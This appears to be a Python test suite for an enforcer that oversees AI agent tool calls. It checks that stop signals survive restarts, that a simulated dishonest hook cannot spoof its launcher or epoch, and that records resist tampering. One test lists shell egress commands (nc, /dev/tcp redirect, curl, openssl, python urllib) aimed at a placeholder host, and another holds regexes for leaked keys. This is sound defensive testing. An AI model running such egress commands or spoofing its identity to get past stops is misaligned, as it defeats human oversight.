"""Reproducible checks for the 2026-11-01 L2 security properties."""
from __future__ import annotations

import json
import re
import subprocess
import tempfile
import time
import unittest
from pathlib import Path

from toolkit.dogfood.enforcer import Enforcer
from toolkit.engine.engine import Engine, verify_chain
from toolkit.engine.replay import run_fixture
from toolkit.sandbox.hook import _network_effects


ROOT = Path(__file__).resolve().parents[3]
FIXTURES = ROOT / "toolkit/fixtures/bed-a-v2/fixtures.jsonl"


def simple_call(epoch: int = 0) -> dict:
    return {
        "call_id": "epoch-probe", "ts": 1.0, "launcher": "test-launcher",
        "policy_owner": "test-owner", "tree": {
            "root_id": "root", "node_id": "root", "parent_id": None,
            "node_path": ["root"], "epoch_path": [epoch], "lease_expires": 100.0,
        }, "channel": "tool", "verb": "fs.read",
        "target": {"system": "fs", "resource": "item", "owner": "self", "environment": "local"},
        "effects": [], "reversible": "none", "credential": "none", "args_digest": "0" * 64,
    }


def complete_replay(fixture: dict) -> tuple[list[dict], list[dict]]:
    engine = Engine(fixture["policy"])
    call_map: dict[str, dict] = {}
    decisions: list[dict] = []
    messages: list[dict] = []
    for event in fixture["events"]:
        kind = event["t"]
        if kind == "declare":
            engine.declare(event["decl"])
        elif kind == "call":
            call = event["call"]
            call_map[call["call_id"]] = call
            decision = engine.decide(call)
            decisions.append({k: decision[k] for k in ("call_id", "outcome", "rule", "snapshot_required")})
            messages.append(decision["message"])
        elif kind == "settle":
            call = call_map[event["call_id"]]
            decision = next(d for d in decisions if d["call_id"] == event["call_id"])
            if decision["outcome"] == "ALLOW":
                engine.settle(call, event["effects"])
        elif kind == "stop":
            engine.stop(event["node"])
        elif kind == "preflight":
            engine.preflight(event["root"], event["boundary"], event["observed"])
    return decisions, messages


class StopEpochTests(unittest.TestCase):
    def test_stop_epoch_survives_engine_restart(self):
        policy = {"policy_owner": "test-owner"}
        first = Engine(policy)
        first.stop("root")
        self.assertEqual(first.decide(simple_call(0))["outcome"], "STALE")

        restarted = Engine.restore(policy, first.records())
        result = restarted.decide(simple_call(0))
        self.assertEqual(result["outcome"], "STALE", "fresh Engine accepted pre-stop epoch")

    def test_stop_epoch_survives_enforcer_restart(self):
        policy = {"policy_owner": "test-owner"}
        with tempfile.TemporaryDirectory() as directory:
            records = str(Path(directory) / "records.jsonl")
            first = Enforcer(policy, records, directory, "root")
            self.assertEqual(first.stop("root")["epoch"], 1)

            restarted = Enforcer(policy, records, directory, "root")
            old_call = simple_call(0)
            result = restarted.decide(old_call)
            self.assertEqual(result["outcome"], "STALE", "restarted enforcer accepted pre-stop epoch")

    def test_dishonest_hook_cannot_adopt_epoch_read_after_stop(self):
        """The launcher registration remains the run's authority after a hook reads /epoch."""
        with tempfile.TemporaryDirectory() as directory:
            records = str(Path(directory) / "records.jsonl")
            first = Enforcer({"policy_owner": "test-owner"}, records, directory, "root",
                             launcher_token="launcher-secret")
            self.assertFalse(first.register_epoch("root", 0)["registered"])
            self.assertTrue(first.register_epoch("root", 0, "launcher-secret",
                                                 "trusted-launcher")["registered"])
            first.stop("root")
            # Simulate a dishonest hook asking GET /epoch and stamping the resulting value.
            epoch_read_by_hook = first.epoch("root")["epoch"]
            ident = {"tree_root": "root", "epoch": epoch_read_by_hook,
                     "lease_expires": time.time()+3600, "launcher": "trusted-launcher",
                     "policy_owner": "test-owner", "workdir": directory}
            event = {"tool_name": "Read", "tool_input": {"file_path": "x"}}
            self.assertFalse(first.hook(event, ident)["allow"])
            # Restart durability covers both the stop and the launcher-owned registration.
            restarted = Enforcer({"policy_owner": "test-owner"}, records, directory, "root",
                                 launcher_token="launcher-secret")
            self.assertFalse(restarted.hook(event, ident)["allow"])
            # A launcher relaunch at the live epoch is the only operation that advances authority.
            self.assertTrue(restarted.register_epoch("root", epoch_read_by_hook,
                                                     "launcher-secret", "trusted-launcher")["registered"])
            self.assertTrue(restarted.hook(event, ident)["allow"])

    def test_hook_cannot_rewrite_registered_launcher_identity(self):
        with tempfile.TemporaryDirectory() as directory:
            records = str(Path(directory) / "records.jsonl")
            enf = Enforcer({"policy_owner": "test-owner"}, records, directory, "root",
                           launcher_token="launcher-secret")
            self.assertTrue(enf.register_epoch("root", 0, "launcher-secret",
                                               "trusted-launcher")["registered"])
            event = {"tool_name": "Read", "tool_input": {"file_path": "x"}}
            ident = {"tree_root": "root", "epoch": 0, "lease_expires": time.time()+3600,
                     "launcher": "attacker", "policy_owner": "test-owner", "workdir": directory}
            self.assertFalse(enf.hook(event, ident)["allow"])
            ident["launcher"] = "trusted-launcher"
            self.assertTrue(enf.hook(event, ident)["allow"])
            restarted = Enforcer({"policy_owner": "test-owner"}, records, directory, "root",
                                 launcher_token="launcher-secret")
            ident["launcher"] = "attacker"
            self.assertFalse(restarted.hook(event, ident)["allow"])

    def test_settled_budget_survives_enforcer_restart(self):
        with tempfile.TemporaryDirectory() as directory:
            for name, tree_budget, window_budget, expected in (
                ("tree", 2, 10, "budget.tree"),
                ("window", 10, 2, "budget.window"),  # contracts v0.4 #1: a window breach is DENY, not SUSPEND
            ):
                with self.subTest(budget=name):
                    policy = {"policy_owner": "test-owner", "classes": {
                        "reach": {"tree_budget": tree_budget, "window_budget": window_budget,
                                  "window_seconds": 60, "unknown_size_reserve": 0}}}
                    records = str(Path(directory) / f"{name}.jsonl")
                    first = Enforcer(policy, records, directory, "root")
                    spent = simple_call()
                    spent["effects"] = [{"cls": "reach", "amount": 2, "where": "fs:item"}]
                    first.settle(spent, spent["effects"])

                    restarted = Enforcer(policy, records, directory, "root")
                    over_budget = simple_call()
                    over_budget["effects"] = [{"cls": "reach", "amount": 1, "where": "fs:item"}]
                    decision = restarted.decide(over_budget)
                    self.assertEqual((decision["outcome"], decision["message"]["reason"]), ("DENY", expected))

    def test_tampered_records_prevent_enforcer_start(self):
        policy = {"policy_owner": "test-owner"}
        with tempfile.TemporaryDirectory() as directory:
            records = Path(directory) / "records.jsonl"
            first = Enforcer(policy, str(records), directory, "root")
            first.stop("root")
            text = records.read_text(encoding="utf-8")
            records.write_text(text.replace('"epoch": 1', '"epoch": 2'), encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "invalid records hash chain"):
                Enforcer(policy, str(records), directory, "root")

    def test_restore_10000_records_under_one_second(self):
        engine = Engine({"policy_owner": "test-owner"})
        call = simple_call()
        for index in range(10_000):
            call["call_id"] = f"restore-{index}"
            engine.decide(call)
        records = engine.records()
        started = time.perf_counter()
        restored = Engine.restore({"policy_owner": "test-owner"}, records)
        elapsed = time.perf_counter() - started
        self.assertEqual(len(restored.records()), 10_000)
        self.assertLess(elapsed, 1.0, f"restore took {elapsed:.3f}s")


class HookClassificationTests(unittest.TestCase):
    def test_requested_shell_egress_forms(self):
        cases = {
            "dev_tcp_redirect": "bash -c 'echo x > /dev/tcp/egress-probe.invalid/443'",
            "openssl_s_client": "openssl s_client -connect egress-probe.invalid:443",
            "nc": "nc egress-probe.invalid 443",
            "curl_variable": "DEST=https://egress-probe.invalid/path; curl \"$DEST\"",
            "python_urllib": "python -c \"import urllib.request; urllib.request.urlopen('https://egress-probe.invalid/')\"",
        }
        actual = {name: _network_effects(command) is not None for name, command in cases.items()}
        self.assertEqual(actual, {
            "dev_tcp_redirect": True,
            "openssl_s_client": True,
            "nc": True,
            "curl_variable": True,
            "python_urllib": True,
        })


class RecordTamperingTests(unittest.TestCase):
    def test_fifty_single_byte_edits_are_detected(self):
        # This is an authentic JSONL chain emitted by Engine, isolated in a temporary directory.
        engine = Engine({"policy_owner": "test-owner"})
        engine.declare({"tree_root": "root", "declared_at": 1.0, "summary": "probe", "intents": []})
        engine.decide(simple_call())
        real_jsonl = "".join(json.dumps(row, sort_keys=True) + "\n" for row in engine.records())
        source = [json.loads(line) for line in real_jsonl.splitlines()]
        self.assertTrue(verify_chain(source))

        detected = 0
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory) / "records.jsonl"
            base.write_text(real_jsonl, encoding="utf-8")
            text = base.read_text(encoding="utf-8")
            for index in range(50):
                lines = text.splitlines()
                record_index = index % len(lines)
                marker = '"record_hash": "'
                start = lines[record_index].index(marker) + len(marker)
                original = lines[record_index][start]
                replacement = "0" if original != "0" else "1"
                lines[record_index] = lines[record_index][:start] + replacement + lines[record_index][start + 1:]
                copy_path = Path(directory) / f"copy-{index}.jsonl"
                copy_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
                parsed = [json.loads(line) for line in copy_path.read_text(encoding="utf-8").splitlines()]
                detected += not verify_chain(parsed)
        self.assertEqual(detected, 50)


class ReplayTests(unittest.TestCase):
    def test_one_hundred_replays_have_identical_decisions_and_messages(self):
        fixtures = [json.loads(line) for line in FIXTURES.read_text(encoding="utf-8").splitlines() if line.strip()]
        self.assertTrue(fixtures)
        for fixture in fixtures:
            baseline = complete_replay(fixture)
            for _ in range(99):
                self.assertEqual(complete_replay(fixture), baseline, fixture["fixture_id"])

    def test_c3_incident_rows_are_caught(self):
        rows = {1, 2, 10, 14, 33, 38, 40}
        fixtures = [json.loads(line) for line in FIXTURES.read_text(encoding="utf-8").splitlines()
                    if line.strip() and json.loads(line).get("incident_row") in rows]
        self.assertEqual({f["incident_row"] for f in fixtures}, rows)
        failures = []
        for fixture in fixtures:
            ok, outcome, _decisions, mismatches = run_fixture(fixture)
            if not ok or outcome == "missed":
                failures.append((fixture["fixture_id"], outcome, mismatches))
        self.assertEqual(failures, [])


class EngineRule3To5Tests(unittest.TestCase):
    def test_rules_3_to_5_reject_stale_mode_boundary_and_zero_ceiling(self):
        policy = {
            "policy_owner": "test-owner", "modes": {"root": "read_only"},
            "boundaries": {"internet": False},
            "classes": {"reach": {"tree_budget": 10, "window_budget": 10,
                                    "window_seconds": 60, "unknown_size_reserve": 1,
                                    "zero_for": ["owner:other"]}},
        }
        cases: list[tuple[str, str, dict, int]] = []
        stale_engine = Engine(policy)
        stale_engine.stop("root")
        cases.append(("rule3_stale_epoch", "STALE", stale_engine, 3))

        mode_engine = Engine(policy)
        mode_call = simple_call()
        mode_call["verb"] = "fs.write"
        cases.append(("rule4_read_only_mode", "DENY", mode_engine, 4))

        boundary_engine = Engine(policy)
        boundary_engine.preflight("root", "internet", True)
        cases.append(("rule4_observed_boundary", "DENY", boundary_engine, 4))

        zero_engine = Engine(policy)
        zero_call = simple_call()
        zero_call["target"]["owner"] = "other"
        zero_call["effects"] = [{"cls": "reach", "amount": 0}]
        cases.append(("rule5_zero_ceiling", "DENY", zero_engine, 5))

        for name, outcome, engine, rule in cases:
            call = mode_call if name == "rule4_read_only_mode" else zero_call if name == "rule5_zero_ceiling" else simple_call()
            decision = engine.decide(call)
            with self.subTest(name=name):
                self.assertEqual((decision["outcome"], decision["rule"]), (outcome, rule))


class TrackedSecretScanTests(unittest.TestCase):
    PATTERNS = (
        ("sk-prefix", re.compile(r"(?<![A-Za-z0-9])sk-[A-Za-z0-9_-]{16,}")),
        ("ghp-prefix", re.compile(r"(?<![A-Za-z0-9])ghp_[A-Za-z0-9]{20,}")),
        ("github_pat-prefix", re.compile(r"(?<![A-Za-z0-9])github_pat_[A-Za-z0-9_]{20,}")),
        ("AKIA-prefix", re.compile(r"(?<![A-Z0-9])AKIA[0-9A-Z]{16}(?![A-Z0-9])")),
        ("JWT-eyJ", re.compile(r"(?<![A-Za-z0-9_-])eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")),
        ("PEM-private-key", re.compile("-----BEGIN " + r"(?:RSA |EC |OPENSSH |DSA )?" + "PRIVATE KEY-----")),
    )

    def test_tracked_files_have_no_key_shaped_strings(self):
        paths = subprocess.check_output(["git", "ls-files", "-z"], cwd=ROOT).decode().split("\0")
        matches = []
        for relative in filter(None, paths):
            path = ROOT / relative
            if not path.is_file():
                continue
            try:
                content = path.read_bytes().decode("latin-1")
            except OSError:
                continue
            for line_no, line in enumerate(content.splitlines(), 1):
                for label, pattern in self.PATTERNS:
                    if pattern.search(line):
                        matches.append(f"{relative}:{line_no} {label}")
        self.assertEqual(matches, [], "key-shaped matches: " + ", ".join(matches))


if __name__ == "__main__":
    unittest.main()
